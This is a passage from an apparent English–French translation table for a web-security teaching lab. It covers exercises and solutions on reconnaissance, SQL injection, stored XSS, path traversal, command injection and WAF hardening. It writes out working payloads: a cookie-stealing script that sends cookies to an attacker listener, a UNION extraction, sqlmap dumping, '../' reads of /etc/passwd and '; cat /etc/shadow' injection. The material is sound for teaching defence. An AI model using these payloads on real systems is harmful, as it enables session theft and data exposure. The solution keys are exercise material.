**différents**. La `victim` cachée parcourt la page des avis en tant qu'administrateur avec
`firefox-esr --headless`, de sorte qu'un XSS stocké voleur de cookie se déclenche ; la `probe` cachée
est le client du correcteur. Les états `solve_*` appliquent chaque partie (`solve_part5`/`6` construisent
le WAF, `solve_part7` le durcissement, `solve_bonus_fix` la requête préparée) et `final` les applique
toutes. Le correcteur lit l'avis stocké, rejoue les attaques et des requêtes légitimes à travers le
WAF, se connecte une fois pour lire les attributs de `Set-Cookie`, lance huit connexions pour voir la
limitation, et vérifie que `book.php` n'est plus injectable. Les formulaires contiennent les secrets
tirés (clé d'API `{api}`, jeton d'administration `{token}`).
""",
    """
Section @@ref:recon@@. From `attacker`, explore `http://{domain}/` on `app`.

1. Read the response headers and the home page source; find the **application version**.
2. Read `http://{domain}/robots.txt`; find the **hidden path** it disallows (besides `/uploads/`).
3. The previous developer left a **backup of the configuration** in the web root; read it and find the
   **database password**.
4. One directory has listing turned on; browse it and name the **file** it reveals.
""":
        """
Section @@ref:recon@@. Depuis `attacker`, explorez `http://{domain}/` sur `app`.

1. Lisez les en-têtes de réponse et la source de la page d'accueil ; trouvez la **version de
   l'application**.
2. Lisez `http://{domain}/robots.txt` ; trouvez le **chemin caché** qu'il interdit (outre `/uploads/`).
3. Le développeur précédent a laissé une **sauvegarde de la configuration** dans la racine web ;
   lisez-la et trouvez le **mot de passe de la base de données**.
4. Un répertoire a le listage activé ; parcourez-le et nommez le **fichier** qu'il révèle.
""",
    """
Section @@ref:sqli@@. `http://{domain}/book.php?id=1` builds its query from `id` by concatenation.

1. Find the **number of columns** the query returns (`ORDER BY n`).
2. The database holds a table of secrets; name it (`UNION SELECT ... FROM information_schema.tables`).
3. Extract the **API key** stored there (by hand, then confirm with `sqlmap -u
   "http://{domain}/book.php?id=1" --dump`).
""":
        """
Section @@ref:sqli@@. `http://{domain}/book.php?id=1` bâtit sa requête à partir de `id` par
concaténation.

1. Trouvez le **nombre de colonnes** que la requête renvoie (`ORDER BY n`).
2. La base contient une table de secrets ; nommez-la (`UNION SELECT ... FROM information_schema.tables`).
3. Extrayez la **clé d'API** qui y est stockée (à la main, puis confirmez avec `sqlmap -u
   "http://{domain}/book.php?id=1" --dump`).
""",
    """
Section @@ref:xss@@. An administrator's browser reloads `http://{domain}/comments.php` every minute.

1. Post a **stored** review whose script sends the visitor's cookie to a listener of yours, e.g. on
   `attacker`: `python3 -m http.server 8000`, then a review body like
   `<script>new Image().src='http://{attacker}:8000/x?c='+document.cookie</script>`.
2. Read the stolen `{cookie}` cookie from your listener and replay it:
   `curl -b '{cookie}=<value>' http://{domain}/admin.php`. Report the **dashboard token** shown.
3. Which **cookie flag** would have stopped the theft? Which **parameter** of `search.php` is also
   vulnerable (reflected)?
""":
        """
Section @@ref:xss@@. Le navigateur d'un administrateur recharge `http://{domain}/comments.php` chaque
minute.

1. Postez un avis **stocké** dont le script envoie le cookie du visiteur à un récepteur à vous, par
   exemple sur `attacker` : `python3 -m http.server 8000`, puis un corps d'avis comme
   `<script>new Image().src='http://{attacker}:8000/x?c='+document.cookie</script>`.
2. Lisez le cookie `{cookie}` volé dans votre récepteur et rejouez-le :
   `curl -b '{cookie}=<valeur>' http://{domain}/admin.php`. Reportez le **jeton du tableau de bord**
   affiché.
3. Quel **attribut de cookie** aurait arrêté le vol ? Quel **paramètre** de `search.php` est aussi
   vulnérable (réfléchi) ?
""",
    """
Section @@ref:files@@.

1. `http://{domain}/view.php?page=about.txt` reads a file under `pages/`. Climb out with `../` and read
   `{flag}`; report its contents.
2. `http://{domain}/tools.php?host=127.0.0.1` pings a host. Inject a second command to read `{token}`;
   report its contents.
""":
        """
Section @@ref:files@@.

1. `http://{domain}/view.php?page=about.txt` lit un fichier sous `pages/`. Sortez avec `../` et lisez
   `{flag}` ; reportez son contenu.
2. `http://{domain}/tools.php?host=127.0.0.1` ping un hôte. Injectez une seconde commande pour lire
   `{token}` ; reportez son contenu.
""",
    """
**Solution.** `cp {recommended} {conf}`; `sed -i 's/^SecRuleEngine .*/SecRuleEngine On/' {conf}`;
`a2enmod security2`; `systemctl reload apache2`. The package's `security2.conf` includes the CRS. The
SQLi and XSS probes return 403, the home page 200.
""":
        """
**Solution.** `cp {recommended} {conf}` ; `sed -i 's/^SecRuleEngine .*/SecRuleEngine On/' {conf}` ;
`a2enmod security2` ; `systemctl reload apache2`. Le `security2.conf` du paquet inclut le CRS. Les
sondes d'injection SQL et de XSS renvoient 403, la page d'accueil 200.
""",
    """
**Solution.** Replace the concatenation with `db()->prepare('SELECT id, title, author, price FROM
books WHERE id = ?')->execute([$id])`. `book.php?id=1` still shows *{title}*; the UNION injection no
longer leaks `{api}`.
""":
        """
**Solution.** Remplacez la concaténation par `db()->prepare('SELECT id, title, author, price FROM
books WHERE id = ?')->execute([$id])`. `book.php?id=1` affiche encore *{title}* ; l'injection UNION ne
fuit plus `{api}`.
""",
    """
A **WAF** inspects requests before the application and blocks those that look like attacks. ModSecurity
is a WAF for Apache; the **OWASP Core Rule Set (CRS)** is a generic rule set it loads. The engine has
three modes: `SecRuleEngine Off` (nothing), **`DetectionOnly`** (logs what it would block, breaks
nothing: how you deploy a WAF the first time), and **`On`** (blocks, status `403`). The CRS scores each
request (**anomaly scoring**) and blocks above a threshold; its **paranoia level** (1 to 4) trades
coverage for false positives. Placed as a reverse proxy, the WAF protects an application you cannot
change — but it is a second line of defence, not a reason to leave the code vulnerable.
""":
        """
Un **WAF** inspecte les requêtes avant l'application et bloque celles qui ressemblent à des attaques.
ModSecurity est un WAF pour Apache ; l'**OWASP Core Rule Set (CRS)** est un jeu de règles générique
qu'il charge. Le moteur a trois modes : `SecRuleEngine Off` (rien), **`DetectionOnly`** (journalise ce
qu'il bloquerait, ne casse rien : ainsi déploie-t-on un WAF la première fois) et **`On`** (bloque,
statut `403`). Le CRS note chaque requête (**score d'anomalie**) et bloque au-delà d'un seuil ; son
**niveau de paranoïa** (1 à 4) échange la couverture contre des faux positifs. Placé en proxy inverse,
le WAF protège une application que vous ne pouvez pas modifier — mais c'est une seconde ligne de
défense, non une raison de laisser le code vulnérable.
""",
    'False positives and exclusions':
        'Faux positifs et exclusions',
    """
**Solution.** `curl -sI http://{domain}/` shows `X-App-Version: {version}` (also in an HTML comment).
`curl -s http://{domain}/robots.txt` disallows `/{path}/`. `curl -s http://{domain}/config.php.bak`
leaks `DB_PASS` = `{pw}`. `curl -s http://{domain}/uploads/` lists `{file}`.
""":
        """
**Solution.** `curl -sI http://{domain}/` montre `X-App-Version: {version}` (aussi dans un commentaire
HTML). `curl -s http://{domain}/robots.txt` interdit `/{path}/`.
`curl -s http://{domain}/config.php.bak` fuit `DB_PASS` = `{pw}`.
`curl -s http://{domain}/uploads/` liste `{file}`.
""",
    """
**Solution.** `ORDER BY 5` errors, `ORDER BY 4` does not: **4** columns. The secret table is
**`secrets`**. The key is in column 2 (shown as the title):
`book.php?id=0 UNION SELECT 1,value,3,4 FROM secrets-- -` → `{api}`.
""":
        """
**Solution.** `ORDER BY 5` échoue, `ORDER BY 4` non : **4** colonnes. La table des secrets est
**`secrets`**. La clé est dans la colonne 2 (affichée comme le titre) :
`book.php?id=0 UNION SELECT 1,value,3,4 FROM secrets-- -` → `{api}`.
""",
    """
**Solution.** The stored review carries a cookie-stealing `<script>`; the bot (admin) loads it and its
browser requests `attacker:8000/x?c={cookie}=<token>`. Replaying the token on `admin.php` shows the
dashboard token **`{secret}`**. `HttpOnly` would have hidden the cookie from JavaScript; `search.php`
reflects **`q`** unescaped.
""":
        """
**Solution.** L'avis stocké porte un `<script>` voleur de cookie ; le bot (administrateur) le charge et
son navigateur demande `attacker:8000/x?c={cookie}=<jeton>`. En rejouant le jeton sur `admin.php` on
obtient le jeton du tableau de bord **`{secret}`**. `HttpOnly` aurait caché le cookie à JavaScript ;
`search.php` renvoie **`q`** sans échappement.
""",
    """
**Solution.** `view.php?page=../../../../../..{flag}` returns **`{fv}`**.
`tools.php?host=127.0.0.1;cat%20{token}` (URL-encoded `;` and space) prints **`{tv}`**.
""":
        """
**Solution.** `view.php?page=../../../../../..{flag}` renvoie **`{fv}`**.
`tools.php?host=127.0.0.1;cat%20{token}` (`;` et l'espace encodés dans l'URL) affiche **`{tv}`**.
""",
    """
**Path traversal**: a file name built from a parameter (`readfile("pages/".$p)`) with `../` climbs out
of the intended directory to read any file the web user can (`../../../../etc/passwd`). **Command
injection**: a parameter passed to a shell (`system("ping ".$h)`) lets `;`, `|` or `` ` `` run another
command (`127.0.0.1; cat /etc/shadow`). Both come from building a path or a command by string
concatenation; both are closed by validating the input and by using APIs that never invoke a shell.
""":
        """
**Traversée de chemin** : un nom de fichier bâti à partir d'un paramètre (`readfile("pages/".$p)`) avec
`../` sort du répertoire prévu pour lire tout fichier accessible à l'utilisateur web
(`../../../../etc/passwd`). **Injection de commande** : un paramètre passé à un shell
(`system("ping ".$h)`) laisse `;`, `|` ou `` ` `` exécuter une autre commande
(`127.0.0.1; cat /etc/shadow`). Les deux viennent de la construction d'un chemin ou d'une commande par
concaténation de chaînes ; les deux se ferment en validant l'entrée et en utilisant des API qui
n'invoquent jamais de shell.
""",
    'A web application firewall and the OWASP CRS':
        'Un pare-feu applicatif web et le CRS OWASP',
    """
XSS runs attacker JavaScript in another user's browser. **Reflected**: a parameter echoed into the
page unescaped runs at once for whoever follows the crafted link. **Stored**: a comment or review
saved unescaped runs for every later visitor. A script can read `document.cookie`: a session cookie
without the **`HttpOnly`** flag is stolen and sent to the attacker, who then replays it. The defences
are output escaping (`htmlspecialchars`), a Content-Security-Policy, and the cookie flags of section
@@ref:hardening@@.
""":
        """
Le XSS exécute du JavaScript de l'attaquant dans le navigateur d'un autre utilisateur. **Réfléchi** :
un paramètre recopié dans la page sans échappement s'exécute aussitôt pour quiconque suit le lien
forgé. **Stocké** : un commentaire ou un avis enregistré sans échappement s'exécute pour chaque
visiteur suivant. Un script peut lire `document.cookie` : un cookie de session sans l'attribut
**`HttpOnly`** est volé et envoyé à l'attaquant, qui le rejoue. Les défenses sont l'échappement en
sortie (`htmlspecialchars`), une Content-Security-Policy, et les attributs de cookie de la section
@@ref:hardening@@.
""",
    'Path traversal and command injection':
        'Traversée de chemin et injection de commande',
    """
When a parameter is concatenated into an SQL query, an attacker changes the query. In an integer
context `id=1`, `id=0 UNION SELECT ...` appends a second result set: the number of columns must match
(find it with `ORDER BY n` until it errors), and the readable columns carry the stolen data. `sqlmap`
automates the discovery and the extraction. The fix is a **prepared statement** (section
@@ref:fix@@): the value is sent apart from the query and can never change it.
""":
        """
Quand un paramètre est concaténé dans une requête SQL, un attaquant modifie la requête. Dans un
contexte entier `id=1`, `id=0 UNION SELECT ...` ajoute un second jeu de résultats : le nombre de
colonnes doit correspondre (trouvez-le avec `ORDER BY n` jusqu'à l'erreur), et les colonnes lisibles
transportent les données volées. `sqlmap` automatise la découverte et l'extraction. La correction est
une **requête préparée** (section @@ref:fix@@) : la valeur est envoyée à part de la requête et ne peut
jamais la modifier.
""",
    'Cross-site scripting (XSS)':
        'Scripts inter-sites (XSS)',
    """
Before attacking, an analyst maps the target: the `Server` and `X-Powered-By` headers and any version
string, the error pages, `robots.txt` (which often names paths the owner would rather hide), leftover
**backup files** (`config.php.bak`, `index.php~`) served as plain text, and **directory listings**
(`Options +Indexes`) that expose files never meant to be linked.
""":
        """
Avant d'attaquer, un analyste cartographie la cible : les en-têtes `Server` et `X-Powered-By` et toute
chaîne de version, les pages d'erreur, `robots.txt` (qui nomme souvent des chemins que le propriétaire
préférerait cacher), les **fichiers de sauvegarde** oubliés (`config.php.bak`, `index.php~`) servis en
texte brut, et les **listages de répertoire** (`Options +Indexes`) qui exposent des fichiers jamais
censés être liés.
""",
    'SQL injection':
        'Injection SQL',
    """
A browser sends an HTTP **request** (a method `GET` / `POST`, a path with a query string, headers, a
body) and the server returns a **response** (a status code, headers, a body). `curl -v` shows both.
Everything the client sends — the path, the query arguments, the headers, the cookies, the body — is
**attacker-controlled**: a server that trusts any of it without checking is where web vulnerabilities
begin.
""":
        """
Un navigateur envoie une **requête** HTTP (une méthode `GET` / `POST`, un chemin avec une chaîne de
requête, des en-têtes, un corps) et le serveur renvoie une **réponse** (un code de statut, des en-têtes,
un corps). `curl -v` montre les deux. Tout ce que le client envoie — le chemin, les arguments de la
requête, les en-têtes, les cookies, le corps — est **contrôlé par l'attaquant** : un serveur qui fait
confiance à l'un d'eux sans le vérifier est le point de départ des vulnérabilités web.
""",
    'Reconnaissance':
        'Reconnaissance',
    'The web, requests and responses':
        'Le web, requêtes et réponses',
    """**Contents**
""":
        """**Sommaire**
""",
}}
